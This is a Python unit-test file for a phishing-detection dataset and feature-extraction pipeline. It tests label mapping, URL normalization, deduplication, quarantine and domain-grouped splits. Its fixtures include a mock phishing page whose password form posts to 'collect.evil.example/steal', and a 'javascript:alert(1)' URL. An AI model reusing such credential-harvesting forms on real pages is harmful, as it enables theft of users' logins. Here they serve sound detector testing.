"""Comprehensive unit & integration tests for Phase 2B Combined Dataset & Offline Extraction Pipeline."""

from __future__ import annotations

import os
import shutil
import sys
import tempfile
import unittest

import numpy as np
import pandas as pd

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT_DIR not in sys.path:
    sys.path.insert(0, ROOT_DIR)

from combined_ml.adapters.compphish_adapter import (  # noqa: E402
    build_compphish_manifest,
    map_compphish_label,
)
from combined_ml.extraction.offline_extractor import (  # noqa: E402
    COMBINED_CORE_FEATURES,
    run_offline_feature_extraction,
    validate_combined_schema,
)
from combined_ml.preprocessing.url_utils import normalize_canonical_url  # noqa: E402
from combined_ml.splitting.domain_splitter import split_by_registrable_domain  # noqa: E402
from combined_ml.validation.deduplicate import (  # noqa: E402
    inspect_archived_html_file,
    validate_and_deduplicate_manifest,
)
from combined_ml.validation.quality_report import generate_quality_reports  # noqa: E402


class TestCompPhishPipeline(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="phishguard_phase2b_")
        self.raw_dir = os.path.join(self.tmp, "raw", "compphish")
        self.html_dir = os.path.join(self.raw_dir, "All_HTML")
        self.manifest_dir = os.path.join(self.tmp, "manifests")
        self.quarantine_dir = os.path.join(self.tmp, "quarantine")
        self.processed_dir = os.path.join(self.tmp, "processed")
        self.reports_dir = os.path.join(self.tmp, "reports")
        for d in (
            self.html_dir,
            self.manifest_dir,
            self.quarantine_dir,
            self.processed_dir,
            self.reports_dir,
        ):
            os.makedirs(d, exist_ok=True)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_label_mapping_and_url_normalization(self):
        self.assertEqual(map_compphish_label(1), 0)  # Phishing
        self.assertEqual(map_compphish_label(0), 1)  # Legitimate
        with self.assertRaises(ValueError):
            map_compphish_label(2)

        norm = normalize_canonical_url("HTTPS://Login.Example.COM:443/auth/signin?next=/home#section")
        self.assertEqual(norm["normalized_url"], "https://login.example.com/auth/signin?next=/home")
        self.assertEqual(norm["domain"], "login.example.com")
        self.assertEqual(norm["registrable_domain"], "example.com")

    def test_html_limits_empty_missing_and_binary(self):
        missing = inspect_archived_html_file(os.path.join(self.html_dir, "missing.txt"))
        self.assertEqual(missing["html_status"], "missing")
        self.assertEqual(missing["html_available"], 0)

        empty_path = os.path.join(self.html_dir, "empty.txt")
        open(empty_path, "wb").close()
        self.assertEqual(inspect_archived_html_file(empty_path)["html_status"], "empty")

        big_path = os.path.join(self.html_dir, "big.txt")
        with open(big_path, "wb") as fh:
            fh.write(b"<html>" + b"a" * 2048 + b"</html>")
        self.assertEqual(inspect_archived_html_file(big_path, max_bytes=1024)["html_status"], "oversized")

        bin_path = os.path.join(self.html_dir, "doc.txt")
        with open(bin_path, "wb") as fh:
            fh.write(b"%PDF-1.5\x00binary")
        self.assertEqual(inspect_archived_html_file(bin_path)["html_status"], "invalid")

    def test_manifest_dedup_conflicts_quarantine_extraction_and_grouped_split(self):
        phish_html = (
            "<html><head><title>Verify Login Account</title></head>"
            "<body><form action='https://collect.evil.example/steal'>"
            "<input type='password'><button>Verify</button></form>"
            "<a href='#'>Home</a><script src='https://cdn.other.org/a.js'></script></body></html>"
        )
        legit_template = "<html><head><title>Example {i}</title></head><body><p>Welcome page {i} domain{i}</p><a href='/about'>About</a></body></html>"

        rows = [
            # 1-2: Conflicting URL labels across different serials -> BOTH quarantined
            {"serial_no": 1, "url": "https://conflict-url.example/login", "label": 1},
            {"serial_no": 2, "url": "https://conflict-url.example/login", "label": 0},
            # 3-4: Duplicate canonical URL same label -> 1 kept, 1 removed
            {"serial_no": 3, "url": "https://dup-phish.example/portal?id=1", "label": 1},
            {"serial_no": 4, "url": "HTTPS://dup-phish.example:443/portal?id=1#frag", "label": 1},
            # 5-6: Conflicting HTML hash across distinct URLs -> BOTH quarantined
            {"serial_no": 5, "url": "https://hash-a.example/x", "label": 1},
            {"serial_no": 6, "url": "https://hash-b.example/y", "label": 0},
            # 7: Invalid URL -> quarantined
            {"serial_no": 7, "url": "javascript:alert(1)", "label": 1},
            # 8: Missing HTML on legitimate domain -> kept with html_available=0 and NaN HTML features
            {"serial_no": 8, "url": "https://no-html-domain.example/page", "label": 0},
        ]

        # Write matching HTML files for 1..6 (8 intentionally omitted for missing-HTML test)
        for serial in (1, 2, 3, 4):
            with open(os.path.join(self.html_dir, f"{serial}.txt"), "w", encoding="utf-8") as fh:
                fh.write(phish_html if serial in (1, 3) else f"{phish_html}<!-- v{serial} -->")
        for serial in (5, 6):
            with open(os.path.join(self.html_dir, f"{serial}.txt"), "w", encoding="utf-8") as fh:
                fh.write("<html><head><title>Shared Identical HTML</title></head><body><p>Identical</p></body></html>")

        # Add 30 URLs under the SAME domain to verify max_per_domain=25 cap
        for k in range(30):
            s = 100 + k
            rows.append({"serial_no": s, "url": f"https://sub{k}.crowded-domain.example/p/{k}", "label": 0})
            with open(os.path.join(self.html_dir, f"{s}.txt"), "w", encoding="utf-8") as fh:
                fh.write(legit_template.format(i=s))

        # Add 8 distinct phishing & legitimate domains so StratifiedGroupKFold has clean groups
        for d in range(8):
            s_p = 200 + d
            rows.append({"serial_no": s_p, "url": f"https://phish-dom-{d}.example/verify/{d}", "label": 1})
            with open(os.path.join(self.html_dir, f"{s_p}.txt"), "w", encoding="utf-8") as fh:
                fh.write(f"<html><head><title>Login Verify {d}</title></head><body><form action='https://x{d}.net/p'><input type='password'></form></body></html>")

            s_l = 300 + d
            rows.append({"serial_no": s_l, "url": f"https://legit-dom-{d}.example/home", "label": 0})
            with open(os.path.join(self.html_dir, f"{s_l}.txt"), "w", encoding="utf-8") as fh:
                fh.write(legit_template.format(i=s_l))

        mapping_xlsx = os.path.join(self.raw_dir, "Mapping_File.xlsx")
        pd.DataFrame(rows).to_excel(mapping_xlsx, index=False)

        adapter_res = build_compphish_manifest(self.raw_dir, self.manifest_dir)
        self.assertEqual(adapter_res["total_discovered"], len(rows))

        dedup_res = validate_and_deduplicate_manifest(
            adapter_res["manifest_df"],
            manifest_dir=self.manifest_dir,
            quarantine_dir=self.quarantine_dir,
            max_per_domain=25,
        )
        st = dedup_res["stats"]
        self.assertEqual(st["conflicting_url_label_quarantined"], 2)
        self.assertEqual(st["conflicting_html_label_quarantined"], 2)
        self.assertEqual(st["duplicate_url_removed"], 1)
        self.assertEqual(st["invalid_url_removed"], 1)
        self.assertEqual(st["domain_cap_removed"], 5)  # 30 - 25 = 5 removed

        clean_df = dedup_res["clean_df"]
        self.assertLessEqual(clean_df["registrable_domain"].value_counts().max(), 25)

        ext_res = run_offline_feature_extraction(clean_df, processed_dir=self.processed_dir, progress_every=0)
        comb_df = ext_res["combined_df"]
        self.assertEqual(ext_res["feature_count"], 55)
        self.assertEqual(len(COMBINED_CORE_FEATURES), 55)
        validate_combined_schema(comb_df)

        # Verify missing HTML preserves NaN (never silently zero-filled)
        no_html_row = comb_df.loc[comb_df["registrable_domain"] == "no-html-domain.example"].iloc[0]
        self.assertEqual(int(no_html_row["html_available"]), 0)
        self.assertTrue(np.isnan(no_html_row["total_forms"]))
        self.assertTrue(np.isnan(no_html_row["visible_text_length"]))

        # Verify extracted login/external form features on dup-phish.example
        phish_row = comb_df.loc[comb_df["registrable_domain"] == "dup-phish.example"].iloc[0]
        self.assertEqual(int(phish_row["html_available"]), 1)
        self.assertEqual(int(phish_row["total_forms"]), 1)
        self.assertEqual(int(phish_row["password_fields"]), 1)
        self.assertEqual(int(phish_row["external_form_actions"]), 1)

        # Quality report check
        q_res = generate_quality_reports(
            adapter_stats={k: v for k, v in adapter_res.items() if k != "manifest_df"},
            dedup_stats=st,
            extract_stats={k: v for k, v in ext_res.items() if k != "combined_df"},
            combined_df=comb_df,
            reports_dir=self.reports_dir,
        )
        self.assertTrue(os.path.isfile(q_res["json_path"]))
        self.assertTrue(os.path.isfile(q_res["md_path"]))

        # Reproducible domain-grouped splitting & anti-leakage check
        split_1 = split_by_registrable_domain(comb_df, self.processed_dir, self.reports_dir, random_state=42)
        split_2 = split_by_registrable_domain(comb_df, self.processed_dir, self.reports_dir, random_state=42)

        self.assertEqual(list(split_1["train_df"]["sample_id"]), list(split_2["train_df"]["sample_id"]))
        self.assertEqual(list(split_1["test_df"]["sample_id"]), list(split_2["test_df"]["sample_id"]))

        d_train = set(split_1["train_df"]["registrable_domain"])
        d_val = set(split_1["val_df"]["registrable_domain"])
        d_test = set(split_1["test_df"]["registrable_domain"])
        self.assertTrue(d_train.isdisjoint(d_val))
        self.assertTrue(d_train.isdisjoint(d_test))
        self.assertTrue(d_val.isdisjoint(d_test))
        # Ensure all 25 rows of crowded-domain.example stayed in exactly ONE split
        hits = sum("crowded-domain.example" in s for s in (d_train, d_val, d_test))
        self.assertEqual(hits, 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
